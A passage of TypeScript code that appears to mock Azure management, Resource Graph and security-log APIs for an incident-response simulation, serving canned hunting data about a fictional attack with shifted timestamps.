    if ((m = /\/roleDefinitions\/([^/]+)$/i.exec(path))) { const k = Object.keys(ROLE).find((x) => ROLE[x][0] === m![1]); return k ? { properties: { roleName: ROLE[k][1], type: k === 'support' ? 'CustomRole' : 'BuiltInRole', permissions: [ALLOWS[k]] } } : this.none(); }
    if (/\/roleAssignments\/[^/]+$/i.test(path)) {
      const i = w.ras.findIndex((r) => eq(r.id, path));
      if (c.m === 'PUT') { const r = { id: path, properties: { ...b.properties, scope: path.split('/providers/Microsoft.Authorization/')[0] } }; if (i < 0) w.ras.push(r); return r; }
      if (i < 0) return this.none('The role assignment is not found.');
      return c.m === 'DELETE' ? void w.ras.splice(i, 1) : w.ras[i];
    }
    if (/\/locks\/[^/]+$/i.test(path)) { if (c.m === 'PUT') { w.locks.set(path, b); return b; } if (!w.locks.has(path)) return this.none('The lock was not found.'); return c.m === 'DELETE' ? void w.locks.delete(path) : w.locks.get(path); }
    if (/\/networkSecurityGroups\/ir-/i.test(path)) return { id: path, ...b };
    const r = w.res.find((x) => path.toLowerCase() === x.id.toLowerCase() || path.toLowerCase().startsWith(x.id.toLowerCase() + '/'));
    if (!r) return this.none();
    const rest = path.slice(r.id.length + 1).split('/').filter(Boolean), a = rest[0] ?? '';
    if (r.type.endsWith('/vaults') && a === 'accessPolicies') {
      const l = b.properties.accessPolicies as J[];
      r.properties.accessPolicies = rest[1] === 'remove' ? r.properties.accessPolicies.filter((x: J) => !l.some((y) => y.objectId === x.objectId)) : [...r.properties.accessPolicies, ...l];
      return r;
    }
    if (a === 'regenerateKey') { r.properties.keyCreationTime = { ...r.properties.keyCreationTime, [b.keyName]: new Date().toISOString() }; return undefined; }
    if (a === 'revokeUserDelegationKeys' || a === 'revokeTokens' || a === 'newpassword') return undefined;
    if (a === 'federatedIdentityCredentials') {
      if (!rest[1]) return { value: r.fics.map((x: J) => ({ id: `${r.id}/federatedIdentityCredentials/${x.name}`, ...x })) };
      const i = r.fics.findIndex((x: J) => x.name === rest[1]);
      if (c.m === 'PUT') { const x = { name: rest[1], ...b }; if (i < 0) r.fics.push(x); else r.fics[i] = x; return x; }
      return i < 0 ? this.none() : c.m === 'DELETE' ? void r.fics.splice(i, 1) : r.fics[i];
    }
    if (a === 'instanceView') return { statuses: [{ code: 'ProvisioningState/succeeded' }, { code: r.power }] };
    if (a === 'deallocate' || (a === 'start' && r.power)) { r.power = a === 'start' ? 'PowerState/running' : 'PowerState/deallocated'; return undefined; }
    if (a === 'runCommands') { if (rest[1]) { const i = r.runs.findIndex((x: J) => x.name === rest[1]); return i < 0 ? this.none() : c.m === 'DELETE' ? void r.runs.splice(i, 1) : r.runs[i]; } return { value: r.runs.map((x: J) => ({ id: `${r.id}/runCommands/${x.name}`, name: x.name, location: r.location, properties: { source: { script: x.script } } })) }; }
    if (r.type.endsWith('/sites')) {
      const slot = a === 'slots' && rest[1] ? r.slots[0] : null, s = slot ?? { ...r, state: r.properties.state, basic: r.basic }, act = slot ? rest.slice(2) : rest, set = (v: string) => (slot ? (slot.state = v) : (r.properties.state = v));
      if (a === 'slots' && !rest[1]) return { value: r.slots.map((x: J) => ({ id: `${r.id}/slots/staging`, name: x.name, properties: { state: x.state } })) };
      if (act[0] === 'stop' || act[0] === 'start') { set(act[0] === 'stop' ? 'Stopped' : 'Running'); return undefined; }
      if (act[0] === 'newpassword') return undefined;
      if (act[0] === 'basicPublishingCredentialsPolicies') { const k = act[1] as 'scm' | 'ftp'; if (c.m === 'PUT') s.basic[k] = b.properties.allow; return { properties: { allow: s.basic[k] } }; }
    }
    if (c.m === 'PATCH' || c.m === 'PUT') {
      if (b.properties) r.properties = { ...r.properties, ...b.properties };
      if (b.identity) { const u = { ...(r.identity?.userAssignedIdentities ?? {}) }; for (const [k, v] of Object.entries(b.identity.userAssignedIdentities ?? {})) if (v === null) delete u[k]; else u[k] = { ...w.res.find((x) => eq(x.id, k))?.properties }; r.identity = b.identity.type === 'None' ? { type: 'None' } : { type: b.identity.type, userAssignedIdentities: u }; }
    }
    return r;
  }

  async rg<T extends Row>(kql: string): Promise<T[]> {
    await this.wait(220);
    const w = this.w, rows = (l: J[]) => clone(l) as unknown as T[], quoted = [...kql.matchAll(/'([^']*)'/g)].map((x) => x[1]);
    const types = (...t: string[]) => w.res.filter((r) => t.some((x) => r.type.endsWith(x)));
    if (kql.includes('summarize n = count()')) return rows([{ n: kql.startsWith('authorizationresources') ? w.ras.length : kql.startsWith('resources') ? types('/vaults', '/storageaccounts').filter((r) => !/backupvaults/.test(r.type)).length : 0 }]);
    if (kql.startsWith('resourcecontainers')) return rows([[SUB, 'Contoso Production'], [DEV, 'Contoso Development']].map(([i, name]) => ({ id: `/subscriptions/${i}`, name, subscriptionId: i, chain: [{ displayName: 'Contoso', name: 'mg-contoso' }, { displayName: 'Tenant Root Group', name: TENANT }] })));
    if (kql.includes('microsoft.authorization/roledefinitions')) return rows(Object.entries(ROLE).map(([k, [g, roleName]]) => ({ id: `${k === 'support' ? `/subscriptions/${SUB}` : ''}/providers/Microsoft.Authorization/RoleDefinitions/${g}`, roleName, roleType: k === 'support' ? 'CustomRole' : 'BuiltInRole', permissions: [ALLOWS[k]] })));
    if (kql.includes('properties.condition')) return rows(w.ras.map((r) => ({ id: r.id, principalId: r.properties.principalId, scope: r.properties.scope, role: r.properties.roleDefinitionId, cond: '' })));
    if (kql.includes('properties.enableRbacAuthorization')) return rows(types('microsoft.keyvault/vaults').map((r) => ({ id: r.id, name: r.name, flag: String(!!r.properties.enableRbacAuthorization) })));
    if (kql.includes('flag = tostring(properties.allowSharedKeyAccess)')) return rows(types('/storageaccounts').map((r) => ({ id: r.id, name: r.name, flag: String(r.properties.allowSharedKeyAccess ?? '') })));
    if (kql.includes("contains 'UserAssigned'")) return rows(w.res.filter((r) => r.identity?.userAssignedIdentities).map((r) => ({ id: r.id, name: r.name, type: r.type, kind: /func-/.test(r.name) ? 'functionapp' : '', identity: r.identity })));
    if (kql.startsWith('authorizationresources') && kql.includes('principalType')) return rows(w.ras.filter((r) => r.properties.principalType !== 'User').map((r) => ({ id: r.id, principalId: r.properties.principalId, holder: r.properties.principalType, scope: r.properties.scope, role: r.properties.roleDefinitionId, properties: r.properties })));
    if (kql.startsWith('authorizationresources')) { const who = quoted.slice(1).map((x) => x.toLowerCase()); return rows(w.ras.filter((r) => who.includes(r.properties.principalId.toLowerCase())).map((r) => ({ id: r.id, principalId: r.properties.principalId, scope: r.properties.scope, role: r.properties.roleDefinitionId, properties: r.properties }))); }
    if (kql.includes('mv-expand policy')) return rows(w.res.filter((r) => r.type.endsWith('/vaults')).flatMap((v) => v.properties.accessPolicies.filter((p: J) => !quoted[1] || eq(p.objectId, quoted[1])).map((policy: J) => ({ id: v.id, name: v.name, policy }))));
    if (kql.includes('identity.userAssignedIdentities')) return rows(w.res.filter((r) => r.identity?.userAssignedIdentities && JSON.stringify(r.identity.userAssignedIdentities).toLowerCase().includes(quoted[0].toLowerCase())).map((r) => ({ id: r.id, name: r.name, type: r.type, identity: r.identity })));
    if (kql.includes('operationalinsights/workspaces')) return rows(w.res.filter((r) => r.type.endsWith('/workspaces')).map((r) => ({ id: r.id, name: r.name, guid: r.properties.customerId })));
    if (kql.includes('operationsmanagement/solutions')) return rows([{ name: 'SecurityInsights(law-sentinel)' }]);
    if (kql.includes('isnotnull(identity)\n')) return rows(w.res.filter((r) => r.identity).map((r) => ({ id: r.id, name: r.name, type: r.type, identity: r.identity })));
    if (kql.includes('| project identity')) return rows(w.res.filter((r) => eq(r.id, quoted[0])).map((r) => ({ identity: r.identity ?? null })));
    const l = w.res.filter((r) => !/networkinterfaces|solutions/i.test(r.type) && (/where id (=~|in~)/.test(kql) ? quoted.some((x) => eq(r.id, x)) : kql.includes('name in~') ? quoted.some((x) => eq(r.name, x)) : eq(r.name, quoted[0]) && (quoted[1] ? eq(r.type, quoted[1]) : true)));
    return rows(l.map((r) => ({ id: r.id, name: r.name, type: r.type, location: r.location, pid: r.properties?.principalId ?? '' })));
  }

  /** Moves the made-up attack to four hours ago, whatever day it is */
  private shift<T>(x: T): T {
    const by = Date.now() - 4 * 3600e3 - Date.parse('2026-12-18T02:30:00Z');
    return JSON.parse(JSON.stringify(x).replace(/2026-12-(\d\d)([T ])(\d\d:\d\d:\d\d)(\.\d+)?(Z?)/g, (_, d: string, s: string, t: string, ms = '', z: string) => { const n = new Date(Math.min(Date.parse(`2026-12-${d}T${t}Z`) + by, Date.now() - 6e5)).toISOString(); return n.slice(0, 10) + s + n.slice(11, 19) + ms + z; }));
  }
  private async canned(hunt: string, side: 's' | 'x', kql: string): Promise<Table> {
    await this.wait(420);
    if (hunt === 'devices') {
      const [names, ids, vms] = [...kql.matchAll(/= dynamic\((\[.*?\])\);/g)].map((m) => JSON.parse(m[1]) as string[]), rows = this.w.mde.filter((d) => ids.includes(d.DeviceId) || names.includes(d.DeviceName) || names.includes(d.DeviceName.split('.')[0]) || vms.includes(d.Azure)).map((d) => ({ ...d, Timestamp: new Date().toISOString() }));
      return { cols: Object.keys(rows[0] ?? { DeviceId: 1 }), rows };
    }
    const big = bigTable(`${hunt}.${side}`, kql);
    if (big) return big;
    if (hunt === 'tables' || hunt === 'fresh') return { cols: ['DataType'], rows: TABLES.map((t) => ({ DataType: t })) };
    const t = (data as unknown as Record<string, Table>)[`${hunt}.${side}`];
    return t ? this.shift(t) : { cols: [], rows: [] };
  }
  logs = (_ws: unknown, kql: string, hunt: string) => this.canned(hunt, 's', kql);
  xdr = (kql: string, hunt: string) => this.canned(hunt, 'x', kql);
}
